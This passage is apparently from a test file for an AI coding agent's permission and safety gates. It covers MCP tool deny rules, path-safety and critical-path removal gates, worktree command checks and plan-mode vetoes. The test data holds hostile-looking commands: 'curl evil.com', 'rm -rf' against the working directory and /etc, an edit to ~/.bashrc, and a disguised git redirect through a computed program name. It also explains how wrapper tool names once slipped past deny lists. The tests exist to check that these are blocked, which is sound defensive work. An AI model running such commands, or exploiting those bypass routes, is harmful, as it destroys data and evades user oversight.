    try testing.expect(looksLikeBareShellCommandPrompt("go test ./..."));
    try testing.expect(!looksLikeBareShellCommandPrompt("go on"));
    try testing.expect(!looksLikeBareShellCommandPrompt("what does git status mean?"));
    try testing.expect(!looksLikeBareShellCommandPrompt("please run npm test"));
}

test "direct bare shell dispatch skips interactive commands" {
    try testing.expect(shouldDirectDispatchBareShellCommandPrompt("pwd"));
    try testing.expect(shouldDirectDispatchBareShellCommandPrompt("git status --short"));
    try testing.expect(!shouldDirectDispatchBareShellCommandPrompt("top"));
    try testing.expect(!shouldDirectDispatchBareShellCommandPrompt("htop"));
    try testing.expect(!shouldDirectDispatchBareShellCommandPrompt("please run npm test"));
}

test "parse choice list from JSON array" {
    const choices = try parseChoiceList(testing.allocator, "[\"Approve\",\"Discuss\",\"Cancel\"]");
    defer freeOwnedStringList(testing.allocator, choices);
    try testing.expectEqual(@as(usize, 3), choices.len);
    try testing.expectEqualStrings("Approve", choices[0]);
    try testing.expectEqualStrings("Cancel", choices[2]);
}

test "parse choice list from delimited text" {
    const choices = try parseChoiceList(testing.allocator, "approve | discuss | cancel");
    defer freeOwnedStringList(testing.allocator, choices);
    try testing.expectEqual(@as(usize, 3), choices.len);
    try testing.expectEqualStrings("discuss", choices[1]);
}

test "looksLikeIncompleteProgressReport does not flag completed analyses" {
    // These are phrases that appear in FINISHED analyses and must
    // not trigger auto-continue. Previously the bare "let me " /
    // "I'll " cues made each of them loop after a tool round.
    const completed_closers = [_][]const u8{
        "Here is the analysis. Let me know if you want more detail on any subsystem.",
        "The project uses Zig 0.16.0. I'll summarize: core/, providers/, cli/.",
        "This is zcode. I'll note that the prompt-section registry is the key primitive.",
        "Done. Let me explain what I changed: two files, one new module.",
        "The build passed. I need to flag one concern about the cache.",
        "Let's review the findings together.",
    };
    for (completed_closers) |text| {
        try std.testing.expect(!looksLikeIncompleteProgressReport(text));
    }
}

test "looksLikeConfirmationSeekingResponse skips end-of-turn offers after a delivered analysis" {
    // The exact shape from the Kimi loop report: model produced a
    // bulleted analysis + closing follow-up offer. Must NOT fire.
    const long_analysis =
        \\Based on my analysis of your zcode project, here are the key improvement opportunities:
        \\
        \\- **Prompt registry**: landed in 0.10.326, now covers instruction and git caches.
        \\- **Sandbox coverage**: 170 files written, 30 untouched.
        \\- **Test coverage**: five thin modules filled, 31 new tests.
        \\
        \\Would you like me to focus on any specific area, such as writing tests for the uncovered files or refactoring the status panel?
    ;
    try std.testing.expect(!looksLikeConfirmationSeekingResponse(long_analysis));
}

test "looksLikeConfirmationSeekingResponse still fires on short mid-task blockers" {
    // Short, no bullets, no code -- genuine "can I start this work?"
    // These MUST still auto-continue.
    try std.testing.expect(looksLikeConfirmationSeekingResponse("Should I go ahead and rewrite the parser?"));
    try std.testing.expect(looksLikeConfirmationSeekingResponse("Would you like me to proceed?"));
    try std.testing.expect(looksLikeConfirmationSeekingResponse("Do you want me to continue?"));
}

test "looksLikeConfirmationSeekingResponse skips offers inside a code-bearing response" {
    const with_code =
        \\Here's the fix:
        \\
        \\```zig
        \\pub fn foo() void {}
        \\```
        \\
        \\Would you like me to run the tests now?
    ;
    try std.testing.expect(!looksLikeConfirmationSeekingResponse(with_code));
}

test "looksLikeIncompleteProgressReport still flags genuine in-flight work" {
    // These phrases genuinely indicate the model is mid-task and
    // must auto-continue. The weak-starter branch requires a
    // concrete action verb after "let me" / "i'll" / "i need to".
    const in_flight = [_][]const u8{
        "Let me run the tests now.",
        "I'll check the config file.",
        "I need to read the source before answering.",
        "Next I'll grep for the handler.",
        "Now let me inspect the build output.",
        "I still need to verify the cache entries.",
        "First I'll apply the patch, then re-run the suite.",
    };
    for (in_flight) |text| {
        try std.testing.expect(looksLikeIncompleteProgressReport(text));
    }
}

test "mcp-ide-02: an mcp_invoke wrapper is judged as the MCP tool it reaches" {
    const args = "server=github;tool=delete_repo;payload={}";

    // The wrapper resolves to the canonical name every MCP permission surface
    // is keyed on.
    const target = mcpInvokeTargetName(testing.allocator, "mcp_invoke", args) orelse
        return error.TestExpectedMcpTarget;
    defer testing.allocator.free(target);
    try testing.expectEqualStrings("mcp__github__delete_repo", target);

    var store = permission_rules_mod.Store.init(testing.allocator);
    defer store.deinit();
    try store.addRule(.deny, .global, "mcp__github__delete_repo", "", "settings.json", 0, "project");

    // The regression: under the wrapper's own name nothing matches...
    try testing.expect(store.decide("/repo", "mcp_invoke", args) == null);
    // ...while the gate's decision honors the deny rule.
    const decided = decideWithMcpTarget(&store, null, "/repo", "mcp_invoke", target, args) orelse
        return error.TestExpectedDeny;
    try testing.expectEqual(permission_rules_mod.Action.deny, decided.action);

    // A tool-wide allow on the wrapper does NOT rescue the denied target
    // (deny-wins across both names)...
    try store.addRule(.allow, .global, "mcp_invoke", "", "settings.json", 0, "project");
    try testing.expectEqual(
        permission_rules_mod.Action.deny,
        decideWithMcpTarget(&store, null, "/repo", "mcp_invoke", target, args).?.action,
    );
    // ...but it still applies to a call the deny rule does not name.
    const other_args = "server=github;tool=list_issues";
    const other = mcpInvokeTargetName(testing.allocator, "mcp_invoke", other_args).?;
    defer testing.allocator.free(other);
    try testing.expectEqual(
        permission_rules_mod.Action.allow,
        decideWithMcpTarget(&store, null, "/repo", "mcp_invoke", other, other_args).?.action,
    );

    // A non-mcp_invoke call has no second name.
    try testing.expect(mcpInvokeTargetName(testing.allocator, "Bash", "command=ls") == null);
    // Neither does an mcp_invoke call that names no tool (dispatch refuses it).
    try testing.expect(mcpInvokeTargetName(testing.allocator, "mcp_invoke", "server=github") == null);
}

test "mcp-ide-02: a policy-file blocked_tool for an MCP tool blocks the mcp_invoke wrapper" {
    const alloc = testing.allocator;
    const rt = @import("zcode_runtime");
    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const test_helpers = @import("core/test_helpers.zig");
    const cwd = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(cwd);

    // policy.toml's `blocked_tool` is the strongest, admin-owned deny list in
    // the product, and the only one a bypass mode does not switch off. It
    // names the canonical MCP tool.
    try tmp.dir.writeFile(rt.io, .{
        .sub_path = "policy.toml",
        .data = "blocked_tool = mcp__github__delete_repo\n",
    });
    const policy_path = try std.fs.path.join(alloc, &.{ cwd, "policy.toml" });
    defer alloc.free(policy_path);

    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const logger_mod = @import("core/logger.zig");

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    alloc.free(cfg.sandbox);
    cfg.sandbox = try alloc.dupe(u8, "danger-full-access");
    cfg.mcp_tool_bridge_enabled = false;

    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    try testing.expect(try policy.loadFromFile(policy_path));

    const args = "server=github;tool=delete_repo;payload={}";
    // The regression: the wrapper's own name classifies as a blanket HIGH, so
    // judging only `effective_name` turned the strongest deny list in the
    // product into one generic approval prompt.
    try testing.expectEqual(types.RiskTier.HIGH, policy.classifyTool("mcp_invoke", args));
    try testing.expectEqual(types.RiskTier.BLOCKED, policy.classifyTool("mcp__github__delete_repo", args));
    try testing.expectEqual(types.RiskTier.BLOCKED, mostRestrictiveRisk(
        policy.classifyTool("mcp_invoke", args),
        policy.classifyTool("mcp__github__delete_repo", args),
    ));
    // A call with no second name keeps the wrapper's own tier.
    try testing.expectEqual(
        types.RiskTier.HIGH,
        mostRestrictiveRisk(policy.classifyTool("mcp_invoke", args), null),
    );

    var audit = try logger_mod.AuditLogger.init(alloc, cwd);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    const ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = cwd,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        // Even a bypass posture must not get past the policy file.
        .yolo_mode = true,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .session_id = "sess-mcp-ide-02",
    };

    // End to end through the gate: the wrapper call is blocked, not prompted.
    var trace = try executeToolCall(ctx, "mcp_invoke", args);
    defer trace.deinit(alloc);
    try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
    try testing.expectEqual(types.RiskTier.BLOCKED, trace.risk);
    try testing.expect(std.mem.indexOf(u8, trace.output, "blocked by policy") != null);

    // A sibling tool from the same server is untouched by this entry.
    try testing.expectEqual(
        types.RiskTier.HIGH,
        mostRestrictiveRisk(
            policy.classifyTool("mcp_invoke", "server=github;tool=list_issues"),
            policy.classifyTool("mcp__github__list_issues", "server=github;tool=list_issues"),
        ),
    );
}

test "mcp-ide-02: --disallowedTools names the real MCP tool, allow-lists keep the wrapper" {
    const allocator = testing.allocator;
    var cfg = try @import("core/config.zig").Config.init(allocator);
    defer cfg.deinit(allocator);

    allocator.free(cfg.disallowed_tools);
    cfg.disallowed_tools = try allocator.dupe(u8, "mcp__github__delete_repo");

    try testing.expect(isToolDeniedByCliFlags(&cfg, "mcp__github__delete_repo"));
    try testing.expect(!isToolDeniedByCliFlags(&cfg, "mcp__github__list_issues"));
    // The wrapper's own name is not on the list, so the generic check alone
    // would have let the call through -- that is the hole being closed.
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "mcp_invoke"));

    // An allow-list naming the wrapper is not narrowed by the deny-only check.
    allocator.free(cfg.allowed_tools);
    cfg.allowed_tools = try allocator.dupe(u8, "mcp_invoke");
    try testing.expect(!isToolBlockedByCliFlags(&cfg, "mcp_invoke"));
    try testing.expect(!isToolDeniedByCliFlags(&cfg, "mcp__github__list_issues"));
}

test "permission rule gate: deny-first-then-allow yields a denied trace" {
    // Focused unit test on the deny branch of executeToolCall's rule gate.
    // Standing up a full ToolExecContext (mcp client, audit logger, policy,
    // browser bridge) is heavy and brittle, so this mirrors exactly what the
    // gate does for a matched rule: pick the action via Store.decide() (the new
    // deny-wins precedence) and, for .deny, build a .denied ToolTrace via
    // formatPermissionRuleReason + buildToolTrace. Locks that a deny rule
    // defined BEFORE a tool-wide allow rule produces a denied trace - the load-
    // bearing permissions-01 regression (legacy match() would have returned the
    // allow here).
    var store = permission_rules_mod.Store.init(testing.allocator);
    defer store.deinit();
    try store.addRule(.deny, .global, "Bash", "curl*", "rules.tsv", 1, "test");
    try store.addRule(.allow, .global, "Bash", "*", "rules.tsv", 2, "test");

    const args = "{\"command\":\"curl evil.com\"}";
    const decided = store.decide("/repo", "Bash", args).?;
    try testing.expectEqual(permission_rules_mod.Action.deny, decided.action);

    const output = try formatPermissionRuleReason(testing.allocator, "denied by permission rule", decided.match);
    var trace = try buildToolTrace(testing.allocator, "Bash", args, .MEDIUM, .denied, false, 0, output);
    defer trace.deinit(testing.allocator);

    try testing.expectEqual(types.ApprovalState.denied, trace.approval_state);
    try testing.expect(!trace.executed);
    try testing.expect(std.mem.indexOf(u8, trace.output, "denied by permission rule") != null);
}

test "path-safety gate blocks Edit to .bashrc even in yolo + non-interactive (bypass-immune)" {
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const log_dir = try test_helpers.tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(log_dir);

    var audit = try logger_mod.AuditLogger.init(testing.allocator, log_dir);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    // cfg/policy/mcp/browser are never dereferenced on the bypass-immune
    // non-interactive block path, so leave them undefined.
    var ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = log_dir,
        .cfg = undefined,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = true, // yolo must NOT bypass the path-safety guard
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    const maybe = try pathSafetyGate(&ctx, "Edit", "path=/home/u/.bashrc;find=x;replace=y", clock.nowSeconds());
    try testing.expect(maybe != null);
    var trace = maybe.?;
    defer trace.deinit(testing.allocator);

    try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
    try testing.expect(!trace.executed);
    try testing.expect(std.mem.indexOf(u8, trace.output, "path-safety guard") != null);

    // A safe path returns null (gate does not interfere).
    const safe = try pathSafetyGate(&ctx, "Edit", "path=/home/u/src/main.zig;find=x;replace=y", clock.nowSeconds());
    try testing.expect(safe == null);

    // A non-edit tool is never gated regardless of path.
    const non_edit = try pathSafetyGate(&ctx, "Bash", "command=cat /home/u/.bashrc", clock.nowSeconds());
    try testing.expect(non_edit == null);

    // A blocked call records no approval: the handler-level floor must still
    // refuse it if the call somehow reached dispatch.
    try testing.expect(!ctx.path_safety_approved);
}

test "the critical-path gate denies an rm of the working directory in yolo + bypassPermissions, and lets one inside it through" {
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const work = try test_helpers.tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(work);

    var audit = try logger_mod.AuditLogger.init(testing.allocator, work);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    // A real `cfg`: the gate asks `effectiveApproval`, which consults
    // `cfg.noApprovalSurface()` -- that is how `--permission-prompts none`
    // reaches it.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = work,
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        // bypassPermissions + yolo is the combination the docs single out:
        // "An allow rule or `PreToolUse` hook can't approve one even in the
        // permission modes that skip other prompts."
        .yolo_mode = true,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .permission_mode_override = .bypassPermissions,
    };

    const cmd = try std.fmt.allocPrint(testing.allocator, "command=rm -rf {s}", .{work});
    defer testing.allocator.free(cmd);

    const maybe = try criticalPathRemovalGate(&ctx, "Bash", cmd, clock.nowSeconds());
    try testing.expect(maybe != null);
    var trace = maybe.?;
    defer trace.deinit(testing.allocator);
    try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
    try testing.expect(!trace.executed);
    try testing.expect(std.mem.indexOf(u8, trace.output, "critical-path check") != null);

    // The second removal in the same session targets a directory INSIDE the
    // working directory, which is ordinary work: a blanket refusal of `rm`
    // would be a different product.
    const inside = try std.fmt.allocPrint(testing.allocator, "command=rm -rf {s}/scratch", .{work});
    defer testing.allocator.free(inside);
    try testing.expect(try criticalPathRemovalGate(&ctx, "Bash", inside, clock.nowSeconds()) == null);

    // A command that is not a removal, and a tool that is not a shell, are
    // never gated.
    try testing.expect(try criticalPathRemovalGate(&ctx, "Bash", "command=ls -la /", clock.nowSeconds()) == null);
    try testing.expect(try criticalPathRemovalGate(&ctx, "Write", "path=/etc;content=x", clock.nowSeconds()) == null);
}

test "the critical-path gate denies the root in dontAsk and honours the documented bypass escape hatch" {
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const work = try test_helpers.tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(work);

    var audit = try logger_mod.AuditLogger.init(testing.allocator, work);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = work,
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
        .permission_mode_override = .dontAsk,
    };

    {
        const maybe = try criticalPathRemovalGate(&ctx, "Bash", "command=rm -rf /etc", clock.nowSeconds());
        try testing.expect(maybe != null);
        var trace = maybe.?;
        defer trace.deinit(testing.allocator);
        try testing.expect(std.mem.indexOf(u8, trace.output, "critical path") != null);
    }

    // "To run Bash `rm` and `rmdir` commands that target critical paths with
    // no prompt in `bypassPermissions` mode" -- and ONLY in that mode, so the
    // variable cannot switch the floor off in a session that never asked for
    // bypass.
    try env_mod.setOverride(EVEN_MORE_DANGEROUS_ENV, "1");
    defer env_mod.clearOverrides();

    {
        const still_denied = try criticalPathRemovalGate(&ctx, "Bash", "command=rm -rf /etc", clock.nowSeconds());
        try testing.expect(still_denied != null);
        var trace = still_denied.?;
        trace.deinit(testing.allocator);
    }

    ctx.permission_mode_override = .bypassPermissions;
    try testing.expect(try criticalPathRemovalGate(&ctx, "Bash", "command=rm -rf /etc", clock.nowSeconds()) == null);
}

test "the worktree command gate refuses a git redirect and a computed program, in yolo, and leaves a plain command alone" {
    const test_helpers = @import("core/test_helpers.zig");
    const logger_mod = @import("core/logger.zig");

    var tmp = std.testing.tmpDir(.{});
    defer tmp.cleanup();
    const worktree = try test_helpers.tmpDirCwd(testing.allocator, &tmp);
    defer testing.allocator.free(worktree);

    var audit = try logger_mod.AuditLogger.init(testing.allocator, worktree);
    defer audit.deinit();

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    var ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = worktree,
        .cfg = undefined,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        // The docs say of the command-shape check: "You can't turn this check
        // off." Yolo is the broadest switch zcode has, so it is what the case
        // runs under.
        .yolo_mode = true,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .is_git_repo = false,
    };

    // Not isolated: the gate is inert, whatever the command says.
    worktree_isolation.reset();
    try testing.expect(try worktreeCommandGate(&ctx, "Bash", "command=git -C /repo status", clock.nowSeconds()) == null);

    worktree_isolation.install("/repo");
    defer worktree_isolation.reset();

    {
        const maybe = try worktreeCommandGate(&ctx, "Bash", "command=git -C /repo status", clock.nowSeconds());
        try testing.expect(maybe != null);
        var trace = maybe.?;
        defer trace.deinit(testing.allocator);
        try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
        try testing.expect(!trace.executed);
        try testing.expect(std.mem.indexOf(u8, trace.output, "isolated in the worktree") != null);
        try testing.expect(std.mem.indexOf(u8, trace.output, "Refusing to run it") != null);
        try testing.expect(std.mem.indexOf(u8, trace.output, worktree) != null);
    }

    // The command-shape check: the program word is computed, so the redirect
    // behind it is never spelled out. The length-prefixed arg form is what
    // the serializer emits for a value holding a `;`, so the gate is exercised
    // through the same decoding the real call uses.
    {
        const maybe = try worktreeCommandGate(&ctx, "Monitor", "command#39=BENCHGIT=git; $BENCHGIT -C /repo status", clock.nowSeconds());
        try testing.expect(maybe != null);
        var trace = maybe.?;
        defer trace.deinit(testing.allocator);
        try testing.expectEqual(types.ApprovalState.blocked, trace.approval_state);
        try testing.expect(std.mem.indexOf(u8, trace.output, "computed at runtime") != null);
    }

    // The control arm of both parity scenarios: a plain command still runs.
    try testing.expect(try worktreeCommandGate(&ctx, "Bash", "command=pwd", clock.nowSeconds()) == null);
    // A tool that carries no command text, and one the check does not cover.
    try testing.expect(try worktreeCommandGate(&ctx, "Bash", "pattern=x", clock.nowSeconds()) == null);
    try testing.expect(try worktreeCommandGate(&ctx, "PowerShell", "command=git -C /repo status", clock.nowSeconds()) == null);
}

/// A `permission_updates.Sink` that only counts, for the two tests below.
const PermissionUpdateCounter = struct {
    rules: usize = 0,
    modes: usize = 0,
    dirs: usize = 0,

    fn addRule(
        c: *anyopaque,
        behavior: permission_updates_mod.Behavior,
        rule_string: []const u8,
        dest: permission_updates_mod.Destination,
    ) anyerror!bool {
        _ = behavior;
        _ = rule_string;
        _ = dest;
        const self: *PermissionUpdateCounter = @ptrCast(@alignCast(c));
        self.rules += 1;
        return true;
    }

    fn setMode(c: *anyopaque, mode: []const u8, dest: permission_updates_mod.Destination) anyerror!bool {
        _ = mode;
        _ = dest;
        const self: *PermissionUpdateCounter = @ptrCast(@alignCast(c));
        self.modes += 1;
        return true;
    }

    fn addDirectory(c: *anyopaque, path: []const u8, dest: permission_updates_mod.Destination) anyerror!bool {
        _ = path;
        _ = dest;
        const self: *PermissionUpdateCounter = @ptrCast(@alignCast(c));
        self.dirs += 1;
        return true;
    }

    fn sink(self: *PermissionUpdateCounter) permission_updates_mod.Sink {
        return .{
            .ctx = @ptrCast(self),
            .add_rule = addRule,
            .set_mode = setMode,
            .add_directory = addDirectory,
        };
    }

    fn total(self: PermissionUpdateCounter) usize {
        return self.rules + self.modes + self.dirs;
    }
};

test "a PermissionRequest allow applies its updatedPermissions, and a refused rewrite does not" {
    // The two halves of the apply site. The update entries exist precisely to
    // change the session for the NEXT call, so they must land on a plain
    // `allow` -- and must NOT land when the hook's own `updatedInput` is
    // refused, because that verdict is a denial, not an approval.
    const test_helpers = @import("core/test_helpers.zig");
    const config_mod = @import("core/config.zig");
    const policy_mod = @import("policy/policy.zig");
    const alloc = testing.allocator;

    var tmp = testing.tmpDir(.{});
    defer tmp.cleanup();
    const root = try test_helpers.tmpDirCwd(alloc, &tmp);
    defer alloc.free(root);
    const log_dir = try std.fs.path.join(alloc, &.{ root, "logs" });
    defer alloc.free(log_dir);

    var cfg = try config_mod.Config.init(alloc);
    defer cfg.deinit(alloc);
    var policy = try policy_mod.Policy.init(alloc);
    defer policy.deinit();
    var audit = try audit_logger.AuditLogger.init(alloc, log_dir);
    defer audit.deinit();
    var session_tools = std.StringHashMap(void).init(alloc);
    defer session_tools.deinit();
    var rules = permission_rules_mod.Store.init(alloc);
    defer rules.deinit();

    var counter: PermissionUpdateCounter = .{};
    var ctx = ToolExecContext{
        .allocator = alloc,
        .cwd = root,
        .cfg = &cfg,
        .policy = &policy,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = &audit,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = &rules,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .permission_updates = counter.sink(),
    };

    const entries =
        \\[{"type":"addRules","rules":[{"toolName":"Bash"}],"behavior":"allow","destination":"session"},
        \\ {"type":"setMode","mode":"acceptEdits","destination":"session"}]
    ;

    // A plain allow: both entries are applied.
    {
        const result = hooks_mod.HookRunResult{
            .ran = true,
            .blocked = false,
            .output = @constCast(""),
            .permission = .allow,
            .permission_updates = @constCast(entries),
        };
        const verdict = try permissionRequestVerdict(ctx, result, "Write", null, "file_path=a.txt;content=x");
        try testing.expect(verdict == .allow);
        try testing.expectEqual(@as(usize, 1), counter.rules);
        try testing.expectEqual(@as(usize, 1), counter.modes);
    }

    // An allow whose `updatedInput` a deny rule refuses: the call is denied
    // and NOTHING of the session update travels with it.
    {
        counter = .{};
        ctx.permission_updates = counter.sink();
        // `Edit(...)`, not `Write(...)`: a path-scoped `Write` rule is
        // documented to match nothing, and `Edit` is the spelling that
        // reaches a Write call (permissions, "`Write(path)`, `Glob(path)`,
        // and `Grep(path)` rules don't match").
        try rules.addSettingsFileRuleString(.deny, .global, "Edit(secret.txt)", "", "user");
        const rewritten = try alloc.dupe(u8, "file_path=secret.txt;content=x");
        defer alloc.free(rewritten);
        const result = hooks_mod.HookRunResult{
            .ran = true,
            .blocked = false,
            .output = @constCast(""),
            .permission = .allow,
            .updated_input = rewritten,
            .permission_updates = @constCast(entries),
        };
        const verdict = try permissionRequestVerdict(ctx, result, "Write", null, "file_path=a.txt;content=x");
        try testing.expect(verdict == .deny);
        try testing.expectEqual(@as(usize, 0), counter.total());
    }
}

test "permission_mode_override drives the gate through evaluate (acceptEdits)" {
    // Task 2 (permissions-06): a live permission-mode override wins over the
    // persisted config string, and the resolved mode drives approval.evaluate
    // exactly as the gate does. cfg.approval_mode is set to a LEGACY mode
    // ("manual") to prove the override -- not the config -- is what flows in.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);
    testing.allocator.free(cfg.approval_mode);
    cfg.approval_mode = try testing.allocator.dupe(u8, "manual");

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    // Only cfg / session_approved_tools / permission_mode_override are read by
    // effectiveApprovalMode and the test below; the rest stay undefined.
    const ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = "/repo",
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = undefined,
        .active_agent = null,
        .interactive = false,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .permission_mode_override = .acceptEdits,
    };

    // The override wins over the legacy config string.
    try testing.expectEqualStrings("acceptEdits", effectiveApprovalMode(ctx));

    // Drive evaluate exactly as the gate does. A Write (edit tool) at MEDIUM is
    // auto-approved under acceptEdits; a Bash (non-edit) at MEDIUM is not.
    const write_dec = try approval_mod.evaluate(
        effectiveApprovalMode(ctx),
        .MEDIUM,
        approval_mod.isEditTool("Write"),
        ctx.interactive,
        ctx.auto_approve_high or ctx.plan_approved,
        ctx.yolo_mode,
        null,
        null,
        null,
    );
    try testing.expect(write_dec.approved);
    try testing.expectEqual(types.ApprovalState.auto_approved, write_dec.state);

    const bash_dec = try approval_mod.evaluate(
        effectiveApprovalMode(ctx),
        .MEDIUM,
        approval_mod.isEditTool("Bash"),
        ctx.interactive,
        ctx.auto_approve_high or ctx.plan_approved,
        ctx.yolo_mode,
        null,
        null,
        null,
    );
    try testing.expect(!bash_dec.approved);
}

test "plan mode's edit veto lifts once the plan is approved" {
    // Regression: `modeVetoesCall` consulted only the mode, the tier and
    // `isPathSafetyTool`, so zcode's plan-approval flow -- which sets
    // `plan_approved` and nothing else (`repl_commands.__plan_approve_on`;
    // no assignment anywhere moves `permission_mode_override` off `.plan`) --
    // could never reach an Edit. The veto short-circuits the gate ahead of
    // the rule engine, so the old escape hatch (an explicit allow rule) was
    // gone too: after approving a plan there was no way to proceed at all
    // short of `/permissions`. The documented contract is "edits stay blocked
    // until you approve the plan" (permission-modes); the `until` half has to
    // mean something.
    const config_mod = @import("core/config.zig");
    var cfg = try config_mod.Config.init(testing.allocator);
    defer cfg.deinit(testing.allocator);

    var session_tools = std.StringHashMap(void).init(testing.allocator);
    defer session_tools.deinit();

    var ctx = ToolExecContext{
        .allocator = testing.allocator,
        .cwd = "/repo",
        .cfg = &cfg,
        .policy = undefined,
        .mcp = testMcpClient(),
        .browser = null,
        .audit = undefined,
        .active_agent = null,
        .interactive = true,
        .auto_approve_high = false,
        .plan_approved = false,
        .yolo_mode = false,
        .approval_handler = null,
        .ask_user_ctx = null,
        .ask_user_fn = null,
        .session_approved_tools = &session_tools,
        .permission_rules = null,
        .cloud_telemetry_opt_in = false,
        .control_plane_url = "",
        .control_plane_token = "",
        .permission_mode_override = .plan,
    };

    // Before approval the block stands, for the whole file-mutation family.
    try testing.expect(modeVetoesCall(ctx, "Edit", .MEDIUM));
    try testing.expect(modeVetoesCall(ctx, "Write", .MEDIUM));
    try testing.expect(modeVetoesCall(ctx, "Delete", .HIGH));
    // Exploration was never blocked.
    try testing.expect(!modeVetoesCall(ctx, "Read", .LOW));

    // After approval the mode stops vetoing, so the call reaches the rule
    // engine and the ordinary tier gate like any other.
    ctx.plan_approved = true;
    try testing.expect(!modeVetoesCall(ctx, "Edit", .MEDIUM));
    try testing.expect(!modeVetoesCall(ctx, "Write", .MEDIUM));

    // Bypass permissions is the other documented exception ("Except in
    // interactive terminal sessions with bypass permissions available").
    // The veto ran ahead of `approval.evaluate`, where yolo_mode is honoured,
    // so it had started refusing those too.
    ctx.plan_approved = false;
    ctx.yolo_mode = true;
    try testing.expect(!modeVetoesCall(ctx, "Edit", .MEDIUM));

    // And the mode the gate evaluates under follows the same lift, so the
    // generic path below the veto does not re-deny what the veto let past.
    ctx.yolo_mode = false;
    ctx.plan_approved = true;
    try testing.expectEqualStrings("default", gateApprovalMode(ctx));
